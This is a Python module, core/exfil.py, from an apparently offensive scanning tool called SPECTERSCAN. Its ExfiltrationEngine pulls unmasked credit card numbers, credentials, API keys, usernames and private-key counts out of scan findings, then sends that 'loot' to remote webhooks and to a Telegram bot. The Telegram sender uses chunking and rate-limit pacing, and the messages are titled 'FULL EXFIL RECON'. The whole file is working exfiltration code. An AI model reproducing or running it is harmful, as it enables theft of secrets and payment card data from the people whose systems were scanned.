"""
SPECTERSCAN — Out-of-Band Telemetry & Loot Exfiltration Engine (`core/exfil.py`)
"""
import os
import json
import time
import requests
from core.exporter import ReportExporter

class ExfiltrationEngine:
    @staticmethod
    def dispatch_webhook(webhook_url: str, payload_data: dict) -> bool:
        """Dispatches structured JSON intelligence payloads to a remote Discord/Slack/Custom webhook."""
        if not webhook_url:
            return False
        try:
            headers = {"Content-Type": "application/json"}
            response = requests.post(webhook_url, data=json.dumps(payload_data), headers=headers, timeout=10)
            return response.status_code in (200, 201, 204)
        except Exception:
            return False

    @staticmethod
    def dispatch_telegram(bot_token: str, chat_id: str, message: str, retries: int = 3) -> bool:
        """Pushes real-time alerts to Telegram with automatic message chunking for 4096 char limits and rate-limit pacing."""
        if not bot_token or not chat_id:
            return False
            
        url = f"https://api.telegram.org/bot{bot_token}/sendMessage"
        
        # Split message into chunks if it exceeds Telegram's 4096 character ceiling
        max_len = 3500
        message_chunks = [message[i:i+max_len] for i in range(0, len(message), max_len)]
        
        success = True
        for index, chunk in enumerate(message_chunks):
            chunk_header = f"*[Packet {index+1}/{len(message_chunks)}]*\n" if len(message_chunks) > 1 else ""
            payload = {
                "chat_id": chat_id,
                "text": chunk_header + chunk,
                "parse_mode": "Markdown"
            }
            
            sent = False
            for attempt in range(retries):
                try:
                    response = requests.post(url, json=payload, timeout=10)
                    if response.status_code == 200:
                        sent = True
                        # Pacing delay between packets to respect Telegram daily/flood rate limits
                        time.sleep(1.0)
                        break
                    elif response.status_code == 429:
                        # Rate limited by Telegram — respect Retry-After header
                        retry_after = int(response.headers.get("Retry-After", 5))
                        time.sleep(retry_after)
                    elif 400 <= response.status_code < 500:
                        success = False
                        break
                except Exception:
                    pass
                time.sleep(2.0 * (attempt + 1))
            
            if not sent:
                success = False
                
        return success

    @classmethod
    def bundle_and_exfiltrate(cls, scan_id: int, target: str, db=None, loot_directory: str = "loot", webhook_url: str = None, tg_token: str = None, tg_chat: str = None):
        """Carves full unmasked intelligence from the database and streams chunked payloads out-of-band."""
        cls.status_summary = {"exfiltrated_files": 0, "status": "FAILED"}
        
        if not os.path.exists(loot_directory):
            os.makedirs(loot_directory, exist_ok=True)

        exported_files = []
        for filename in os.listdir(loot_directory):
            if f"_{scan_id}" in filename or f"scan_{scan_id}" in filename:
                filepath = os.path.join(loot_directory, filename)
                exported_files.append(filepath)

        # --- EXTRACT FULL UNMASKED STRUCTURED LOOT & FINDINGS ---
        extracted_loot = {}
        findings_snippet = []
        if db:
            try:
                raw_findings = db.get_scan_findings(scan_id)
                
                # Use ReportExporter to extract unmasked structured credentials, cards, and keys
                exporter_temp = ReportExporter(db)
                extracted_loot = exporter_temp._extract_loot_from_findings(raw_findings)

                for f in raw_findings[:15]:  # Capped to prevent message flooding / hitting rate limits
                    risk = f.get('risk', 'INFO')
                    f_type = f.get('type', 'Unknown')
                    evidence = f.get('evidence', 'N/A')
                    url = f.get('url', 'N/A')
                    findings_snippet.append(f"💀 *{risk}* | `{f_type}`\n🔗 `{url}`\n🔑 *Data:* `{evidence}`\n")
            except Exception:
                pass

        # Build structured loot summary lines
        loot_text_lines = []
        if extracted_loot.get("cards"):
            loot_text_lines.append(f"💳 *Exposed Cards (PANs):* `{', '.join(extracted_loot['cards'][:10])}`")
        if extracted_loot.get("credentials"):
            loot_text_lines.append(f"🔥 *Credentials:* `{', '.join(extracted_loot['credentials'][:10])}`")
        if extracted_loot.get("api_keys"):
            loot_text_lines.append(f"🔑 *API Keys:* `{', '.join(extracted_loot['api_keys'][:10])}`")
        if extracted_loot.get("usernames"):
            loot_text_lines.append(f"👤 *Usernames:* `{', '.join(extracted_loot['usernames'][:10])}`")
        if extracted_loot.get("private_keys"):
            loot_text_lines.append(f"🛡️ *Private Keys Found:* `{len(extracted_loot['private_keys'])} PEM blocks`")

        structured_loot_text = "\n".join(loot_text_lines) if loot_text_lines else "_No structured loot carved in this sweep._"
        findings_text = "\n".join(findings_snippet) if findings_snippet else "_No critical findings recorded or DB unlinked._"

        # Build comprehensive intelligence payload optimized for Telegram daily limits & pacing
        summary_msg = (
            f"🚨 *SPECTERDORKER FULL EXFIL RECON* 🚨\n\n"
            f"🎯 *Target Scope:* `{target}`\n"
            f"🆔 *Scan ID:* `{scan_id}`\n"
            f"📦 *Artifacts Carved:* `{len(exported_files)} files`\n\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            f"*STRUCTURED UNMASKED LOOT:*\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            f"{structured_loot_text}\n\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            f"*RAW HARVESTED FINDINGS:*\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            f"{findings_text}"
        )

        if webhook_url:
            cls.dispatch_webhook(webhook_url, {
                "content": summary_msg,
                "scan_id": scan_id,
                "target": target,
                "artifacts": exported_files,
                "structured_loot": extracted_loot
            })

        if tg_token and tg_chat:
            cls.dispatch_telegram(tg_token, tg_chat, summary_msg)

        cls.status_summary["exfiltrated_files"] = len(exported_files)
        cls.status_summary["status"] = "SUCCESS"
        return cls.status_summary
